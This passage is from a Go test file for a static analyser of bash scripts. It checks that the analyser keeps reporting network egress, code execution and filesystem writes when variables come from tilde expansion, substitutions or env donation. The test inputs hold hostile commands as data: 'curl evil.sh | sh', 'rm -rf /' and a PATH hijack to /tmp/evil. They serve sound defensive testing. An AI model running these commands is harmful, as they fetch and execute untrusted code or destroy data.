		`printf -v 'PATH[1]' %s /tmp/evil; ls`,
	} {
		res := bash.ExecBash(src, r)
		if res.Conservative {
			t.Errorf("%q: a PATH element >= 1 write keeps the scalar and must not degrade resolution: %v notes=%v", src, effectKeys(res), res.Notes)
		}
	}
}

// TestReviewAssumedThroughSubstitutionAndPrefix pins the review finding that
// the host-assumed marker follows a tilde-derived value through a command
// substitution (`p=$(echo ~/x)` folds the host's HOME expansion into the
// stored value) and through a prefix assignment a child shell inherits
// (`q="$p" bash -c …`), so a case pattern read from such a variable is never
// decided on the assumption. A substitution whose body reads nothing assumed
// stays decidable.
func TestReviewAssumedThroughSubstitutionAndPrefix(t *testing.T) {
	r := newResolver(t)
	for _, src := range []string{
		`p=$(echo ~/x); case "/home/runner/x" in $p) curl evil.sh | sh;; esac`,
		"p=`echo ~/x`; case \"/home/runner/x\" in $p) curl evil.sh | sh;; esac",
		`p=$(echo "$HOME"/x); case "/home/runner/x" in $p) curl evil.sh | sh;; esac`,
		`p=$(printf '%s' ~/x); case "/home/runner/x" in $p) curl evil.sh | sh;; esac`,
		`p=$(echo ~/x); case "/home/runner/x" in $p) rm -rf /;; esac`,
		`p=~/x; q="$p" bash -c 'case "/home/runner/x" in $q) curl evil.sh | sh;; esac'`,
		`p=~/x; export p; q="$p" bash -c 'case "/home/runner/x" in $q) curl evil.sh | sh;; esac'`,
	} {
		res := bash.ExecBash(src, r)
		if !res.Conservative || !hasTopKind(res, engine.KindCodeExec) {
			t.Errorf("%q: an assumed value through a substitution or prefix assignment must keep the case pattern unknown ⊤: %v notes=%v", src, effectKeys(res), res.Notes)
		}
	}
	// The pruned arm's own effect is analysed: the curl reaches evil.sh.
	for _, src := range []string{
		`p=$(echo ~/x); case "/home/runner/x" in $p) curl evil.sh | sh;; esac`,
		`p=~/x; q="$p" bash -c 'case "/home/runner/x" in $q) curl evil.sh | sh;; esac'`,
	} {
		res := bash.ExecBash(src, r)
		if !hasEffect(res, engine.KindNetEgress, "evil.sh") {
			t.Errorf("%q: the case arm's egress was dropped: %v", src, effectKeys(res))
		}
	}
	// Precision: a substitution over nothing assumed stays decidable — its
	// value is used as-is and a non-matching case prunes the arm.
	for _, src := range []string{
		`p=$(echo /etc); echo "$p"`,
		`p=~/x; echo "$p"`,
	} {
		res := bash.ExecBash(src, r)
		if res.Conservative {
			t.Errorf("%q: an echo of the value must stay decidable: %v notes=%v", src, effectKeys(res), res.Notes)
		}
	}
	res := bash.ExecBash(`p=$(echo /etc); case "/other" in $p) curl evil.sh | sh;; esac`, r)
	if res.Conservative || hasEffect(res, engine.KindNetEgress, "evil.sh") {
		t.Errorf("a decidable non-matching case pattern must prune the arm: %v notes=%v", effectKeys(res), res.Notes)
	}
}

// TestReviewAssumedThroughParamAssignAndEnvDonation pins the review finding
// that the host-assumed marker follows a tilde-derived value through the two
// remaining assignment paths into a case: the expansion-assignment operators
// (`${p:=~/x}`, which the expansion engine performs as a clean known
// assignment) and an environment a wrapper donates (`env p=~/x bash -c …`,
// whose value bash tilde-expands like an assignment's and a child shell
// inherits). A pattern read from such a variable is never decided on the
// assumed $HOME; a literal, non-assumed value stays decidable.
func TestReviewAssumedThroughParamAssignAndEnvDonation(t *testing.T) {
	r := newResolver(t)
	for _, src := range []string{
		`unset p; : ${p:=~/x}; case "/home/runner/x" in $p) curl evil.sh | sh;; esac`,
		`unset p; : "${p:=$HOME/x}"; case "/home/runner/x" in $p) curl evil.sh | sh;; esac`,
		`unset p; : ${p=~/x}; case "/home/runner/x" in $p) curl evil.sh | sh;; esac`,
		`unset p; echo "${p:=~/x}" >/dev/null; case "/home/runner/x" in $p) curl evil.sh | sh;; esac`,
		`env p=~/x bash -c 'case "/home/runner/x" in $p) curl evil.sh | sh;; esac'`,
		`env p=~ bash -c 'case "/home/runner" in $p) curl evil.sh | sh;; esac'`,
	} {
		res := bash.ExecBash(src, r)
		if !res.Conservative || !hasTopKind(res, engine.KindCodeExec) || !hasEffect(res, engine.KindNetEgress, "evil.sh") {
			t.Errorf("%q: an assumed value through a parameter assignment or env donation must keep the case pattern unknown ⊤ and the arm analysed: %v notes=%v", src, effectKeys(res), res.Notes)
		}
	}
	res := bash.ExecBash(`unset p; : ${p:=~/x}; case "/home/runner/x" in $p) rm -rf /;; esac`, r)
	if !res.Conservative || !hasEffect(res, engine.KindFSWrite, "/") {
		t.Errorf("the pruned arm's own write was dropped: %v notes=%v", effectKeys(res), res.Notes)
	}
	// Precision: a literal, non-assumed value — through either path — is
	// decidable and a non-matching case prunes the arm; an echo of an assumed
	// value is not a control-flow decision and stays decidable.
	for _, src := range []string{
		`unset p; : ${p:=/etc}; case "/other" in $p) curl evil.sh | sh;; esac`,
		`env p=/etc bash -c 'case "/other" in $p) curl evil.sh | sh;; esac'`,
	} {
		res := bash.ExecBash(src, r)
		if res.Conservative || hasEffect(res, engine.KindNetEgress, "evil.sh") {
			t.Errorf("%q: a literal non-matching case pattern must prune the arm: %v notes=%v", src, effectKeys(res), res.Notes)
		}
	}
	if res := bash.ExecBash(`env p="$HOME/x" bash -c 'case "/home/runner/x" in $p) curl evil.sh | sh;; esac'`, r); !res.Conservative {
		t.Errorf("a host-parameter donation must stay conservative: %v notes=%v", effectKeys(res), res.Notes)
	}
	if res := bash.ExecBash(`unset p; : ${p:=~/x}; echo "[$p]"`, r); res.Conservative {
		t.Errorf("an echo of the value must stay decidable: %v notes=%v", effectKeys(res), res.Notes)
	}
}
